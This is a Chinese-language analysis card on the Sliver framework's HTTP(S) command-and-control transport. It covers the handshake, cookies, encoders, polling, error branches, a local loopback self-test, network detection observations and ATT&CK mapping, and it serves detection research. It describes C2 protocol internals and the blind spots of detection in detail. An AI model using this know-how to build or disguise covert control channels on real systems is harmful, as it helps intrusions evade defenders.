校验：运行时注入密钥与临时端口，例如 `CSKF_ENCODER_KEY=<64位小写十六进制> CSKF_C2_PORT=<C2_PORT> ./demo.exe`（或 `go run main.go`）；`<ENCODER_KEY>` 当场随机生成，不写入任何文件。本机以随机生成的 32 字节密钥和随机高位端口实际运行，退出码 0，标准输出 18 行 JSONL，事件序列为 `session.start`、`selftest.pass`（共 8 次，夹在 `http.fallback`、`poll.timeout`、`session.post`、`poll.envelope` 之间）、`selftest.ok`；未启动 Sliver 服务端、未连接外部主机、未执行载荷，验证后已删除临时目录与 `demo.exe`。

## 预期行为与失败分支

**正常流程（文档核对；第 1–8 步另经辅助单元本机离线自检，未运行 Sliver 服务端）**

1. 握手：植入体 `SessionInit` 生成随机会话密钥，`HTTPSessionInit{Key}` 经 Age 封装后由 `establishSessionID` 以随机编码器匿名 POST（`httpclient.go:180-198,372-434`）；服务端读取（≤8 MiB）→ 编码器解码/解压 → 前 32 字节查构建、余下 Age 解包 → `HTTPSessionInit` 反序列化 → 新 32 位十六进制会话 ID → 会话密钥加密会话 ID → 同一编码器编码写出 `200`，并设 `HttpOnly`、`Secure=false` 的 Cookie（`http.go:592-675`）。辅助单元第 1 步用 base64 握手：返回 `200`、`Set-Cookie: JSESSIONID=<32 位十六进制>; HttpOnly`，响应体 base64 解码并 AES-GCM 解密后得到同一会话 ID，通过。
2. 无效 nonce 的匿名请求（nonce 取模后为演示表中不存在的编号 9）：`getEncoder` 找不到编码器 → `anonymousHandler` 走 `stagerHandler`，无匹配后 `defaultHandler` 返回 `404`（`http.go:579-590,828-864`）；辅助单元第 2 步实测 `404`。
3. 无待发信封的轮询：已认证 GET 带合法 nonce，`pollHandler` 等到超时写 `204` 空体（`http.go:760-764`）；辅助单元第 3 步实测 `204` 且响应体长度 0。
4. gzip 编码的 POST（`Envelope{Type:1, Data:"ping"}` 加密后再 gzip）：服务端解码/解压 → 解密 → 解包 → 处理器桩入队 `{Type:1, Data:"pong"}` → 只回 `202` 空体（`http.go:681-727`）；辅助单元第 4 步实测 `202` 空体。真实 Sliver 中 `Type` 对应 `sliverpb.MsgRegister`、`MsgTunnelData`、`MsgPing` 等处理器（`server/handlers/handlers.go:237-255`），本卡不执行。
5. hex 编码的 GET 取回小信封：`200`，响应体经 hex 解码 → AES-GCM 解密 → 解包得到 `Type=1, Data="pong"`；因写入量小，Go 自动补 `Content-Length`，`TransferEncoding` 为空（辅助单元第 5 步断言 `resp.ContentLength == len(body)`）。
6. 大响应：再 POST `Envelope{Type:2}` 让处理器桩入队 6000 字节 `Data`，用 nop 编码 GET 取回：`200`、`Transfer-Encoding: chunked`，解码解密解包后 `Type=2`、`Data` 长度 6000（辅助单元第 6 步实测；6000 字节用于越过 Go 对小响应自动加 `Content-Length` 的阈值）。
7. 已认证会话携带无效 nonce：`authenticatedHandler` 把 `getEncoder` 失败当作关闭，`closeHandler` 将请求内所有 Cookie 以 `MaxAge=-1` 回写、`RemoveIf` 移除会话、关闭 `ImplantConn` 并回 `202`（`http.go:560-564,814-825`）；旧 Cookie 再请求时 `getHTTPSession` 查不到会话，落入匿名分支并因 nonce 无效得到 `404`（辅助单元第 7 步实测 `202` → `404`）。
8. 伪造 Cookie：Cookie 值 `000…0`（32 个 0）查不到会话 → 匿名分支；POST 40 个零字节经 base64 解码后前 32 字节摘要不匹配 `0x42…` → `404`（辅助单元第 8 步实测）。

**失败分支**

- 配置错误（辅助单元实测）：缺 `CSKF_ENCODER_KEY` 退出码 `1`（`E_ARG`）；`CSKF_ENCODER_KEY=abcd` 等长度/大小写不合规退出码 `3`（`E_VERIFY`）；`CSKF_C2_HOST=192.168.1.10`、`CSKF_C2_PORT=70000`、`CSKF_URI=api/v1`、非法 `CSKF_LOG_LEVEL` 均退出码 `1`（`E_ARG`）；端口已被占用退出码 `2`（`E_NET`，`err` 形如 `E_NET: listen tcp 127.0.0.1:<port>: bind: ...`）；`os.IsPermission(err)` 时退出码 `4`（`E_PERM`）；任何自检断言失败退出码 `3`（`E_VERIFY`）。这些短码与退出码是本卡辅助单元按 D02 §3 的约定，Sliver 上游没有对应机制。
- 匿名握手失败（静态，`http.go:595-638`）：读体失败、解码失败、解码后长度不足 32 字节、摘要查不到构建、构建配置查不到、Age 解密失败、会话 ID 加密失败，均记日志并回退 `defaultHandler`（配置了 `Website` 时可能返回静态站内容 `200`，否则 `404`）；`HTTPSessionInit` 反序列化失败或 `KeyFromBytes` 失败只记日志后直接 `return`，不写状态码，客户端会读到空响应并在 `encoder.Decode` 处报错。
- 已认证 POST 失败（静态，`http.go:681-703,768-792`）：读体失败 `readReqBody` 返回错误，调用方再次调用 `defaultHandler`；解码失败或解密失败时 `readReqBody` 已调用 `defaultHandler` 并返回 `ErrDecodeFailed`/`ErrDecryptFailed`，调用方又调用一次 `defaultHandler`，会产生重复写状态码（Go 日志通常报 `superfluous response.WriteHeader call`，线上仍为第一次的 `404`/静态页）；`proto.Unmarshal` 失败回退 `404`。`Envelope.ID == 0` 且 `Type` 不在处理器表时静默忽略，仍回 `202`；处理器返回 `nil` 时没有待发信封。
- 轮询分支（静态，`http.go:729-766`）：连接已关闭或 `Send` 收到 `nil` 时直接返回，不写状态；客户端断开（`req.Context().Done()`）直接返回；加密失败时仍写 `200` 但密文为空，客户端对其 `Decode`/`Decrypt` 会报错而不是收到 `204`；`LongPollTimeout` 配置小于 1 秒时被抬到 `minPollTimeout=1s`。
- 会话与 Cookie 边界（静态，`http.go:866-881`）：`getHTTPSession` 只看 Cookie 值不看名字，也不校验 Domain/Path；任何能猜到或截获 32 位十六进制会话 ID 的请求都会被当作已认证。Cookie 未设置 `Secure`/`SameSite`/有效期，明文 HTTP 部署时会在网络明文传输；辅助单元未实现 TLS，正是按回环演示这一形态。
- 上游未核对项：`util/encoders` 未归档，Base64 字母表、gzip 压缩细节、`LimitedDecoder.DecodeWithMaxLen` 的限长失败语义无法从快照确认；`cryptography` 未归档，ChaCha20Poly1305 的 nonce 长度、AAD 是否确为会话 ID、防重放缓存的实现细节只能以 [Transport Encryption.md](../../Sliver/docs/sliver-docs/pages/docs/md/Transport%20Encryption.md) 与 [机制与源码拆解.md](../../Sliver源码架构/机制与源码拆解.md) 的文档描述为参考，列为 **待核实**。
- 上游文档与实现差异：[HTTPS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/HTTPS%20C2.md) 写 nonce 查询参数名固定为 `_` 并给出扩展名到请求类型的固定对应，而固定提交客户端随机生成参数名与路径段/扩展名（`httpclient.go:200-231,611-674`）；文档还说编码器可在 Base64/Hex/Gzip/English/PNG 等之间选择，但实际编号取决于数据库（`encoders.go:65-75`），写检测规则时以源码为准。

## 对应检测观测

以下为静态推导的观测方向，未在库内或本机对真实 Sliver 流量实测；规则需在授权靶场按实际采集字段验证。库内 [Sliver 源码架构检测映射](../../Sliver源码架构/检测映射.md) 第 2.4 节（第 46–50 行）已给出 HTTP(S) 会话网络侧判据、第 3.2/3.3 节给出 Sigma/Suricata 方向、第 4 节列出“传输内层不可见”“随机化”盲区；[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 2.2 节是 Cobalt Strike jQuery profile 示例而非 Sliver、第 2.3 节与 [JA3/JA4 指纹构造注释](../../C2流量与协议特征/拆解注释/JA3与JA4指纹构造注释.md) 给出 JA3/JA4 字段口径。**检测映射文档尚未列出 Sliver HTTP 专用规则，本卡把 Sliver 特征回填到上述方向，不声称已有成品规则。**

- **URI 形态**：默认 profile 路径由 2–4 个 2–4 字符的随机段加 2–4 字符文件名构成，扩展名从 `js`、空串、`php` 中随机（`http-c2.go:148-167`、`httpclient.go:611-674`）；每次请求随机段都变，但同一次会话内目录段通常保持、文件名与 nonce 变化。观测字段：Web 代理/Zeek `http.log` 的 `uri`、`method`、`host`，Nginx/Apache 访问日志的请求行，Suricata `http.uri`；判据是“同一 Host 上路径段与文件名长度稳定但取值每次变化”，单一 URI 正则不可靠（`检测映射.md:50`）。
- **查询串与 nonce**：`UrlParam` 模式每次带一个参数名长度等于 `NonceQueryLength`（默认 1，单字符 `a-z`）的参数，值为十进制串中随机夹 0–2 个 `a-z` 字母；多个参数时 `values.Encode()` 按名字排序（`httpclient.go:200-231`）。这是 Sliver 固定提交客户端较有辨识度的组合，但需与路径随机段同时出现、多次统计确认；注意匿名握手与轮询/提交使用同一机制。
- **HTTP 头顺序与 UA**：按 Go `net/http` 官方 `Request.write`（`request.go`）顺序，客户端线上请求为“请求行 → `Host` → `User-Agent` → `Content-Length`/`Transfer-Encoding`/`Trailer`/`Connection` → 其余头按字段名排序（`Cookie` 在其内）→ 额外头 → 空行”；`req.Header.Set` 注入的 profile 头会按名字排序而不是按 profile 书写顺序出现，`req.Host` 可由 `HostHeader` 选项覆盖，`http` 明文时额外带 `Upgrade-Insecure-Requests: 1`（`httpclient.go:248-321`）。UA 来自模板变量 `userAgent`，profile 的 `UserAgent` 可与浏览器模板拼接；由于 UA 显式设置，通常看不到 Go 默认的 `Go-http-client/1.1`。客户端 `http.Transport` 在调用方未设 `Accept-Encoding`、且不是 `Range`/`HEAD` 请求、`DisableCompression` 为假时，会自动在 `extraHeaders` 写入 `Accept-Encoding: gzip`（按 `Request.write` 顺序位于排序常规头与 `Cookie` 之后、空行之前）；若该头由 Transport 自己添加而响应带 `Content-Encoding: gzip`，Transport 会透明解压并删除响应的 `Content-Encoding` 与 `Content-Length`（Go 1.27.5 `net/http/transport.go` 的 `DisableCompression` 注释与 `roundTrip` 中 `requestedGzip` 分支，2026-12-22 核对；Sliver 编码器对请求/响应体的 gzip 属于应用层，与这里的 HTTP 内容编码不是同一层）。库内 [gohttp.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/gohttp.go) 的 `ProxyConnectHeader` 也带同一 UA。观测字段：代理/Zeek `http.log` 的 `user_agent`、`request_headers` 顺序（若采集保留顺序），以及 `Host` 与 TLS SNI 是否一致。
- **Cookie**：握手后请求带 `Cookie: <名单名>=<32 位小写十六进制>`；Cookie 名从默认 32 个名字（`JSESSIONID`、`rememberMe`、`authToken` 等，`http-c2.go:236-318`）或自定义 profile 列表随机取，服务端只认值不认名（`http.go:866-881`）；关闭会话时响应会为请求中每个 Cookie 写 `Max-Age=0` 的过期指令（Go `http.SetCookie` 对 `MaxAge<0` 输出 `Max-Age=0`）。观测字段：`http.log` 的 `cookie`/`set_cookie`、`cookie_vars`；单个 32 位十六进制 Cookie 值在多次请求中保持不变、会话结束后突然消失，是会话生命周期线索。
- **方法与状态码序列**：路由只收 GET/POST（`http.go:377`）；匿名握手 POST → `200` 带 `Set-Cookie`；已认证 POST → `202` 空体；已认证 GET → `200` 密文或 `204` 空体；失败/关闭/探测 → `404` 或 `202`（带过期 Cookie）后紧跟 `404`。观测字段：`http.log`/`eve.json` 的 `method`、`status_code`、`resp_body_len`、`request_body_len`、`resp_mime_types`；`POST 202` 与 `GET 204` 组合比单一状态码更有意义，但 REST API 也可能出现，需要结合大小与节律。
- **响应头与分帧**：默认仅 `Cache-Control: no-store, no-cache, must-revalidate`（且 profile 中仅对 GET 配置，`http-c2.go:170-177`）；握手响应带 `Set-Cookie` 且无 `Secure`；未显式设 `Content-Type`，由 Go 自动嗅探；Go 服务器按字段名排序写响应头（`header.go` 的 `sortedKeyValues`）。小响应自动带 `Content-Length`，较大信封响应在 HTTP/1.1 下为 `Transfer-Encoding: chunked`（`server.go` 的 `ResponseWriter.Write`/`chunkWriter` 注释；RFC 9112 §6.1/§6.2/§7.1）；`TLSNextProto` 为空 map，TLS 上不协商 HTTP/2。`Server` 头默认不随机，`RandomizeJARM` 的 TLS 随机化不等同于 `RandomVersionHeaders`（`http.go:158-168,482-485`）。
- **TLS 与 JA3/JA4**：客户端 `tls.Config{InsecureSkipVerify: true}`、`IdleConnTimeout: time.Millisecond`（`gohttp.go:38-75`）；服务端默认用 Go `crypto/tls` + 自签 RSA 证书（`http.go:240-258`），`RandomizeJARM` 为真时 `MinVersion` 可降到 TLS 1.0/1.1 并随机截取 cipher 列表（8 个以上，至少一个现代 RSA ECDHE 套件，`http.go:260-337`）。JA3/JA4 应反映植入体所用 Go 版本与平台，而不是 Sliver 独有常量；`InsecureSkipVerify` 不影响服务端证书外观，不能凭自签证书或 JA3 命中直接归因为 Sliver（`检测映射.md:84`、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 2.3、4 节）。观测字段：Zeek `ssl.log`、Suricata `tls.ja3.hash`/`tls.ja3s.hash`、JA4 插件输出、证书自签与 SNI 缺失。
- **载荷与节律**：POST 体是高熵密文的编码结果，长度随任务载荷变化；GET 轮询在没有任务时约每 1–2 秒一次 `204`（`DefaultLongPollTimeout` 与 Jitter 均 1 秒、最小 1 秒，`http.go:801-812`），有任务时 `200` 响应体大小接近任务结果经压缩编码后的长度。观测字段：`http.log` 的 `request_body_len`/`response_body_len`、`eve.json` 的 `http.length`、流持续时间与请求间隔；内容熵需在代理有 TLS 明文或端点采集时才能算。
- **服务端日志与主机侧**：Sliver 服务端 DEBUG 日志会打印 `Start http session request`、`Session request`、`Poll time out`、`Started new session with http session id: <32 位十六进制>`（`http.go:593,682,656,761`），`accessLog` 记录 `remoteAddr - RequestURI - User-Agent`（第 458 行）；这些日志含完整查询串与非截断会话 ID，属于敏感运行记录，只可在隔离靶场观察、不得入库为真实日志。辅助单元按 D02 输出 JSONL，在主机侧可作为“进程只连回环、少量 200/202/204 请求”的测试噪声，不应用于生产规则。
- **ATT&CK 映射**：HTTP 应用层承载对应 `T1071.001`（Application Layer Protocol: Web Protocols，父技术 `T1071`，战术 Command and Control / TA0011），会话载荷加密对应 `T1573`（Encrypted Channel，子技术 `T1573.001` Symmetric Cryptography、`T1573.002` Asymmetric Cryptography）；两个页面均已核对（2026-12-22）。库内检测映射文件尚未写入这两个编号，引用时以官方页面与本卡为准。
- **误报与盲区**：随机路径段、随机扩展名、单字母随机查询参数与 UA 模板使固定签名很快失效；CDN、前端框架和普通 REST 轮询同样会出现 204/202 与随机资源名；`Website` 静态站回退让探测请求得到普通 `200` 页面；没有 TLS 解密时只能看到主机名/证书/长度/节律。JA3/JA4 命中只能说明握手参数组合相似，不能证明是 Sliver。

## 清理与回滚

- 本卡交付只新增本文件，未改其他源码、配置或数据库，未启动 Sliver 服务端与植入体，未提交二进制。验证辅助单元时在系统临时目录生成 `main.go`、`demo.exe`、`out.jsonl` 与分段草稿，验证完成后已全部删除，不留在仓库或用户目录。
- 若在本机复验辅助单元：运行 `go run main.go` 或 `./demo.exe` 后进程会完成自检自行退出；若中途终止，结束对应 `go`/`demo` 进程，检查 `CSKF_C2_PORT` 端口无监听，删除临时目录及编译产物；`gofmt`/`go vet` 不产生文件。确认 `CSKF_ENCODER_KEY` 只在当前 shell 环境变量中临时存在，未写入任何文件或日志。
- 若在授权隔离靶场按本卡思路实际运行 Sliver 的 `http`/`https` 监听：在 Sliver 控制台停止该 job 或结束服务端进程，确认 `<C2_PORT>` 已释放（如 `ss -ltnp | grep <C2_PORT>`，PowerShell 可用 `Get-NetTCPConnection -LocalPort <C2_PORT>`）；清理该测试实例的 `~/.sliver` 数据目录、profile、自签证书与数据库（仅限专用测试账户/主机），删除生成的测试植入体、抓包、`http.log`/`eve.json` 与 Sliver 调试日志；这些操作本卡未执行。
- 回滚检查：无残留监听进程或端口、无临时 Go 文件/二进制/`sliver-envelope-*` 临时文件、无真实密钥/令牌/外部主机地址写入任何已提交文件、未把运行记录或日志摘要写入正式文档；本卡不涉及注册表、系统服务、驱动或防火墙改动。

## 来源与许可

- 上游仓库：BishopFox/sliver，<https://github.com/BishopFox/sliver>，固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`，GPL-3.0（许可证见 [Sliver/LICENSE](../../Sliver/LICENSE)），库内取得日期 2026-12-20；本卡只作静态对照与短段注释摘录，**未复制大段上游源码**，摘录与衍生说明遵守 GPL-3.0 署名与许可要求。库内归档与核对：[Sliver README](../../Sliver/README.md)、[上游原文 README](../../Sliver源码架构/上游原文/README.md)、[server/c2/http.go](../../Sliver/server/c2/http.go)、[server/c2/envelope_reader.go](../../Sliver/server/c2/envelope_reader.go)、[server/encoders/encoders.go](../../Sliver/server/encoders/encoders.go)、[server/configs/http-c2.go](../../Sliver/server/configs/http-c2.go)、[server/c2/mtls.go](../../Sliver/server/c2/mtls.go)（第 390–408 行调用）、[server/c2/wireguard.go](../../Sliver/server/c2/wireguard.go)（第 500–525 行调用）、[sliver.proto](../../Sliver/protobuf/sliverpb/sliver.proto)、[httpclient.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go)、[gohttp.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/gohttp.go)、[core/connnection.go](../../Sliver源码架构/上游原文/sliver/server/core/connnection.go)、[server/handlers/handlers.go](../../Sliver源码架构/上游原文/sliver/server/handlers/handlers.go)、[go.mod](../../Sliver源码架构/上游原文/sliver/go.mod)、[HTTPS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/HTTPS%20C2.md)、[Transport Encryption.md](../../Sliver/docs/sliver-docs/pages/docs/md/Transport%20Encryption.md)、[Traffic Encoders.md](../../Sliver/docs/sliver-docs/pages/docs/md/Traffic%20Encoders.md)。
- 库内中文拆解与检测映射：[Sliver 源码架构：机制与源码拆解](../../Sliver源码架构/机制与源码拆解.md)、[检测映射](../../Sliver源码架构/检测映射.md)（第 2.4 节 HTTP(S) 会话网络侧、第 4 节盲区）、[传输层与信封编码](../../Sliver源码架构/拆解注释/传输层与信封编码.md)、[任务模型与 Envelope](../../Sliver源码架构/拆解注释/任务模型与Envelope.md)、[Sliver 架构与 C2 配置拆解](../../Sliver架构与C2配置拆解.md)、[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[JA3 与 JA4 指纹构造注释](../../C2流量与协议特征/拆解注释/JA3与JA4指纹构造注释.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[控制通道与远程任务 README](../../README.md)、[代码卡 README](../README.md)。
- 配套契约与规范：[数据契约](../../../../../项目文档/数据契约.md)（代码卡节）、[写作规范](../../../../../项目文档/写作规范.md)、[公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（D02，占位符、日志与错误短码）、[协议与帧格式约定.md](../协议与帧格式约定.md)（D03 自研信封）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-03 需求行）。
- 官方资料核对（均于 2026-12-22 经 WebFetch 读取原文）：Go 1.27.5 `net/http` 源码 <https://raw.githubusercontent.com/golang/go/go1.27.5/src/net/http/server.go>（`ResponseWriter.Write` 自动补 `Content-Type`/`Content-Length`、`chunkWriter` 分块注释、`Server` 超时字段、请求体读完再写响应）、<https://raw.githubusercontent.com/golang/go/go1.27.5/src/net/http/header.go>（`sortedKeyValues` 按 `strings.Compare` 排序、`writeSubset` 跳过非法头名）、<https://raw.githubusercontent.com/golang/go/go1.27.5/src/net/http/request.go>（`Request.write` 的 Host/User-Agent/头排序顺序、`reqWriteExcludeHeader`、`AddCookie` 合并为单个 `Cookie` 行）、<https://raw.githubusercontent.com/golang/go/go1.27.5/src/net/http/transport.go>（`Transport.DisableCompression` 注释与 `roundTrip` 的 `requestedGzip` 分支：未自设 `Accept-Encoding`、非 `Range`/`HEAD` 时自动加 `Accept-Encoding: gzip` 并透明解压响应）、<https://pkg.go.dev/net/textproto>（`CanonicalMIMEHeaderKey`）、<https://pkg.go.dev/net/http>（页面在 `type Header` 处截断，故上述注释改从源码核对）；protobuf 编码文档 <https://protobuf.dev/programming-guides/encoding/>（varint、wire type 0/1/2/3/4/5、`(field_number << 3) | wire_type`、LEN 前缀、字段顺序不保证、解析器须能处理未知字段）；RFC 1952《GZIP file format specification》<https://www.rfc-editor.org/rfc/rfc1952>（ID1=0x1f、ID2=0x8b、CM=8 表示 deflate，解压器须检查魔数与方法；gzip 本身不含 HTTP 分块）；RFC 9112《HTTP/1.1》<https://www.rfc-editor.org/rfc/rfc9112>（§6.1：1xx/204 响应不得带 `Transfer-Encoding`；§6.2：带 `Transfer-Encoding` 不得再带 `Content-Length`；§6.3：长度判定优先级；§7.1：`chunked-body`/`chunk-size`/`last-chunk`/`trailer` 语法）；Go 下载页 <https://go.dev/dl/>（核对时列出 go1.27.5 与 go1.26.12；D02 的 Go 基线表为 1.22+，上游 `go.mod` 声明 `go 1.27.3`）。MITRE ATT&CK 页面 <https://attack.mitre.org/techniques/T1071/001/>（Application Layer Protocol: Web Protocols，子技术 of T1071，Tactic: Command and Control）与 <https://attack.mitre.org/techniques/T1573/>（Encrypted Channel，子技术 T1573.001/T1573.002）均已打开核对标题与元数据。另用 WebSearch 定位 Sliver HTTP C2 资料，未采用第三方博客或百科作为源码事实依据，实现细节一律回到固定提交归档核对。
- 本卡原创部分（对照说明、注释整理、独立校验单元）：项目补写，MIT 许可；编写日期 2026-12-22；辅助校验单元仅使用 Go 标准库，不含上游代码。未解决风险：`util/encoders`、`cryptography`、`proxy` 包未随库内快照归档，编码器字母表/压缩参数、ChaCha20Poly1305 的 nonce 与 AAD、会话密钥防重放实现只能以文档为参考；辅助单元用 AES-256-GCM、固定演示编码器编号与环境变量密钥，不能与真实 Sliver 互通；`git` 操作与提交由主代理完成，本卡未执行任何 git 命令。
